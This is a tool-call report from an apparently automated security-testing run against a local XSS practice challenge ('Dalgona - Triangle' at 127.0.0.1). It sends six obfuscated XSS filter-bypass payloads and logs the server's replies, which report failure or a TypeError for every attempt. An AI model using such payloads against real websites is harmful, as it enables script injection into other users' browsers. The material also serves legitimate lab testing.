# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: bypass_xss_prototype_restore
- **Call ID**: 3ETF3eIDmjnGaMePHKQMZYRtM0b

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=delete%20window.alert;window.__proto__.alert(/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=Object.setPrototypeOf(window,{alert:function(s){throw%20s}});alert(/XSS/.source)%3E
    /page?name=%22%3E%3Csvg/onload=document.write(String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,39,88,83,83,39,41,60,47,115,99,114,105,112,116,62))%3E
    /page?name=%22%3E%3Csvg/onload=eval(decodeURIComponent('%61%6c%65%72%74(%2f%58%53%53%2f)'))%3E
    /page?name=%22%3E%3Csvg/onload=window.name='XSS';onerror=alert;throw%20name%3E
    /page?name=%22%3E%3Csvg/onload=Function.prototype.constructor('ale'+'rt(/XSS/.source)')()%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/6] /page?name=%22%3E%3Csvg/onload=window.name='XSS';onerror=alert;throw%20name%3E -> Status: 200, Size: 1050 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=Object.setPrototypeOf(window,{alert:function(s){throw%20s}});alert(/XSS/.source)%3E -> Status: 200, Size: 1091 bytes
[info] [3/6] /page?name=%22%3E%3Csvg/onload=document.write(String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,39,88,83,83,39,41,60,47,115,99,114,105,112,116,62))%3E -> Status: 200, Size: 1150 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=Function.prototype.constructor('ale'+'rt(/XSS/.source)')()%3E -> Status: 200, Size: 971 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=delete%20window.alert;window.__proto__.alert(/XSS/.source)%3E -> Status: 200, Size: 969 bytes
[info] [4/6] /page?name=%22%3E%3Csvg/onload=eval(decodeURIComponent('%61%6c%65%72%74(%2f%58%53%53%2f)'))%3E -> Status: 200, Size: 953 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #5: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4043888226.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=window.name='XSS';onerror=alert;throw%20name%3E
Status: 200
Size: 1050 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:27:36 GMT
Content-Length: 1050


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.name=;onerror=alert;throw name>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.name=;onerror=alert;throw name>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=Object.setPrototypeOf(window,{alert:function(s){throw%20s}});alert(/XSS/.source)%3E
Status: 200
Size: 1091 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:27:39 GMT
Content-Length: 1091


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.setPrototypeOf(window,{alert:function(s){throw s}});alert(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.setPrototypeOf(window,{alert:function(s){throw s}});alert(/XSS/.source)>">
  24 |                 </form>
  25 |             </div>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Object.setPrototypeOf(window,{alert:function(s){throw s}});alert(/XSS/.source)>">
                                                                                                                                                                             ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload=document.write(String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,39,88,83,83,39,41,60,47,115,99,114,105,112,116,62))%3E
Status: 200
Size: 1150 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:27:39 GMT
Content-Length: 1150


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=document.write(String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,39,88,83,83,39,41,60,47,115,99,114,105,112,116,62))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=document.write(String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,39,88,83,83,39,41,60,47,115,99,114,105,112,116,62))>">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=Function.prototype.constructor('ale'+'rt(/XSS/.source)')()%3E
Status: 200
Size: 971 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:27:39 GMT
Content-Length: 971


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Function.prototype.constructor('ale' 'rt(/XSS/.source)')()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Function.prototype.constructor('ale' 'rt(/XSS/.source)')()>">
                                                                                                                                                     ^~~~              
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=delete%20window.alert;window.__proto__.alert(/XSS/.source)%3E
Status: 200
Size: 969 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:27:39 GMT
Content-Length: 969


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=delete window.alert;window.__proto__.alert(/XSS/.source)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=delete window.alert;window.__proto__.alert(/XSS/.source)>">
                                                                                                                                                       ^~~~          
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Csvg/onload=eval(decodeURIComponent('%61%6c%65%72%74(%2f%58%53%53%2f)'))%3E
Status: 200
Size: 953 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:27:39 GMT
Content-Length: 953


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=eval(decodeURIComponent('alert(/XSS/)'))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=eval(decodeURIComponent('alert(/XSS/)'))>">
                                                                                                                                           ^~~~      
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%3E%3Csvg/onload=window.name='X...   200      1050      
[info] 2      /page?name=%22%3E%3Csvg/onload=Object.setProt...   200      1091      
[info] 3      /page?name=%22%3E%3Csvg/onload=document.write...   200      1150      
[info] 6      /page?name=%22%3E%3Csvg/onload=Function.proto...   200      971       
[info] 1      /page?name=%22%3E%3Csvg/onload=delete%20windo...   200      969       
[info] 4      /page?name=%22%3E%3Csvg/onload=eval(decodeURI...   200      953       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
